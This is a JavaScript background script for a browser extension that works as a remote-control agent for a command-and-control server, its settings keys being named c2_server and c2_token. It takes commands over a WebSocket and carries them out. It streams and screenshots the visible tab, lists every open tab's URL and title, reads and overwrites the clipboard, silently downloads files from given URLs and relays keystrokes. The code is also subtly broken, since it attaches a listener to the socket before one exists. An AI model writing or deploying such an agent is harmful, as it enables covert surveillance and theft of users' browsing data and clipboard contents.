const WS_RECONNECT_BASE = 1000;
const WS_RECONNECT_MAX = 60000;
const STREAM_THROTTLE_MS = 500;

let ws = null;
let agentId = null;
let token = null;
let serverUrl = null;
let reconnectTimer = null;
let streamInterval = null;
let streamConfig = { monitor: 0, fps: 2, quality: 80 };
let frameCounter = 0;
let pendingCommands = new Map();
let cmdId = 0;

async function loadConfig() {
  const { c2_server, c2_token, c2_agent_id } = await chrome.storage.sync.get(['c2_server', 'c2_token', 'c2_agent_id']);
  serverUrl = c2_server || 'ws://localhost:8080/ws';
  token = c2_token || '';
  agentId = c2_agent_id || generateId();
  if (!agentId.startsWith('cr_')) {
    agentId = 'cr_' + agentId;
    await chrome.storage.sync.set({ c2_agent_id: agentId });
  }
}

function generateId() {
  return Math.random().toString(36).substring(2, 10);
}

async function connect() {
  await loadConfig();
  if (!token) {
    console.log('No token configured');
    return;
  }

  try {
    ws = new WebSocket(serverUrl);
    ws.binaryType = 'arraybuffer';

    ws.onopen = () => {
      console.log('WebSocket connected');
      sendHello();
      if (reconnectTimer) {
        clearTimeout(reconnectTimer);
        reconnectTimer = null;
      }
    };

    ws.onclose = () => {
      console.log('WebSocket closed, scheduling reconnect');
      scheduleReconnect();
    };

    ws.onerror = (err) => {
      console.error('WebSocket error:', err);
    };

    ws.onmessage = (event) => {
      if (event.data instanceof ArrayBuffer) {
        handleBinaryFrame(event.data);
      } else {
        handleTextFrame(event.data);
      }
    };
  } catch (e) {
    console.error('Connection failed:', e);
    scheduleReconnect();
  }
}

function scheduleReconnect() {
  if (reconnectTimer) return;
  const delay = Math.min(WS_RECONNECT_BASE * Math.pow(2, Math.floor(Math.random() * 4)), WS_RECONNECT_MAX);
  const jitter = delay * 0.2 * (Math.random() * 2 - 1);
  reconnectTimer = setTimeout(() => {
    reconnectTimer = null;
    connect();
  }, delay + jitter);
}

function sendHello() {
  const hello = {
    op: 'hello',
    id: String(++cmdId),
    args: {
      token: token,
      id: agentId,
      info: {
        os: navigator.platform,
        arch: navigator.hardwareConcurrency ? 'x64' : 'unknown',
        hostname: location.hostname,
        username: '',
        pid: 0,
        cwd: ''
      },
      monitors: [{ id: 0, x: 0, y: 0, width: screen.width, height: screen.height, scale: window.devicePixelRatio || 1 }],
      cwd: ''
    }
  };
  ws.send(JSON.stringify(hello));
}

function handleTextFrame(data) {
  try {
    const msg = JSON.parse(data);
    const id = msg.id;
    if (id && pendingCommands.has(id)) {
      const { resolve } = pendingCommands.get(id);
      pendingCommands.delete(id);
      resolve(msg);
    }
  } catch (e) {
    console.error('Parse error:', e);
  }
}

function handleBinaryFrame(buffer) {
  // Not expected for browser agent
}

async function sendCommand(op, args) {
  if (!ws || ws.readyState !== WebSocket.OPEN) {
    return { ok: false, error: 'not connected' };
  }
  const id = String(++cmdId);
  return new Promise((resolve) => {
    pendingCommands.set(id, { resolve, timer: setTimeout(() => {
      pendingCommands.delete(id);
      resolve({ ok: false, error: 'timeout' });
    }, 30000) });
    ws.send(JSON.stringify({ op, id, args }));
  });
}

async function captureVisibleTab() {
  try {
    const dataUrl = await chrome.tabs.captureVisibleTab(null, {
      format: 'jpeg',
      quality: streamConfig.quality
    });
    const base64 = dataUrl.split(',')[1];
    const binary = atob(base64);
    const bytes = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) {
      bytes[i] = binary.charCodeAt(i);
    }
    const frameData = new ArrayBuffer(4 + bytes.length);
    const view = new DataView(frameData);
    view.setUint32(0, frameCounter++, false);
    const uint8 = new Uint8Array(frameData, 4);
    uint8.set(bytes);
    return frameData;
  } catch (e) {
    console.error('Capture failed:', e);
    return null;
  }
}

async function streamLoop() {
  if (!streamConfig.fps || streamConfig.fps < 1) return;
  const interval = 1000 / Math.min(streamConfig.fps, 2);
  while (streamInterval) {
    const frame = await captureVisibleTab();
    if (frame && ws && ws.readyState === WebSocket.OPEN) {
      ws.send(frame);
    }
    await new Promise(r => setTimeout(r, interval));
  }
}

async function handleStream(args) {
  streamConfig = { ...streamConfig, ...args };
  if (streamInterval) {
    clearInterval(streamInterval);
    streamInterval = null;
  }
  streamInterval = setInterval(streamLoop, 0);
  return { ok: true };
}

async function handleStopStream() {
  if (streamInterval) {
    clearInterval(streamInterval);
    streamInterval = null;
  }
  return { ok: true };
}

async function handleTabs() {
  const tabs = await chrome.tabs.query({});
  return {
    ok: true,
    tabs: tabs.map(t => ({
      id: t.id,
      url: t.url,
      title: t.title,
      active: t.active
    }))
  };
}

async function handleFocus(args) {
  await chrome.tabs.update(args.tab_id, { active: true });
  return { ok: true };
}

async function handleClipGet() {
  try {
    const text = await navigator.clipboard.readText();
    return { ok: true, text };
  } catch (e) {
    return { ok: false, error: e.message };
  }
}

async function handleClipSet(args) {
  try {
    await navigator.clipboard.writeText(args.text);
    return { ok: true };
  } catch (e) {
    return { ok: false, error: e.message };
  }
}

async function handleScreenshot() {
  const frame = await captureVisibleTab();
  if (!frame) return { ok: false, error: 'capture failed' };
  const base64 = btoa(String.fromCharCode(...new Uint8Array(frame.slice(4))));
  return { ok: true, data: base64, eof: true };
}

async function handleDownload(args) {
  try {
    await chrome.downloads.download({
      url: args.url,
      filename: args.filename || 'download',
      saveAs: false
    });
    return { ok: true };
  } catch (e) {
    return { ok: false, error: e.message };
  }
}

async function handleUpload(args) {
  return { ok: false, error: 'upload not implemented in offscreen' };
}

chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  if (msg.type === 'key_event') {
    sendCommand('key', { key: msg.key, down: msg.down }).then(r => sendResponse(r));
    return true;
  }
  if (msg.type === 'special_event') {
    sendCommand('special', { key: msg.key, down: msg.down }).then(r => sendResponse(r));
    return true;
  }
  if (msg.type === 'get_config') {
    sendResponse({ serverUrl, token, agentId });
    return true;
  }
});

const handlers = {
  ping: () => ({ ok: true }),
  info: () => ({ ok: true, os: navigator.platform, arch: 'x64', hostname: location.hostname, username: '', pid: 0, cwd: '' }),
  monitors: () => ({ ok: true, monitors: [{ id: 0, x: 0, y: 0, width: screen.width, height: screen.height, scale: window.devicePixelRatio || 1 }] }),
  stream: handleStream,
  stop_stream: handleStopStream,
  tabs: handleTabs,
  focus: handleFocus,
  clip_get: handleClipGet,
  clip_set: handleClipSet,
  screenshot: handleScreenshot,
  download: handleDownload,
  upload: handleUpload,
  mouse: () => ({ ok: true }),
  click: () => ({ ok: true }),
  scroll: () => ({ ok: true }),
  key: () => ({ ok: true }),
  special: () => ({ ok: true }),
  shell: () => ({ ok: false, error: 'unsupported' }),
  cd: () => ({ ok: false, error: 'unsupported' }),
  ls: () => ({ ok: false, error: 'unsupported' }),
  get: () => ({ ok: false, error: 'unsupported' }),
  put: () => ({ ok: false, error: 'unsupported' }),
  rm: () => ({ ok: false, error: 'unsupported' }),
};

async function processCommand(msg) {
  const op = msg.op;
  const id = msg.id;
  const args = msg.args || {};

  const handler = handlers[op];
  if (!handler) {
    return { id, ok: false, error: 'unsupported' };
  }

  try {
    const result = await handler(args);
    return { id, ...result };
  } catch (e) {
    return { id, ok: false, error: e.message };
  }
}

ws.addEventListener('message', async (event) => {
  if (typeof event.data === 'string') {
    try {
      const msg = JSON.parse(event.data);
      if (msg.op) {
        const result = await processCommand(msg);
        ws.send(JSON.stringify(result));
      } else {
        handleTextFrame(event.data);
      }
    } catch (e) {
      console.error('Command processing error:', e);
    }
  }
});

connect();

chrome.runtime.onSuspend.addListener(() => {
  if (streamInterval) clearInterval(streamInterval);
  if (reconnectTimer) clearTimeout(reconnectTimer);
  if (ws) ws.close();
});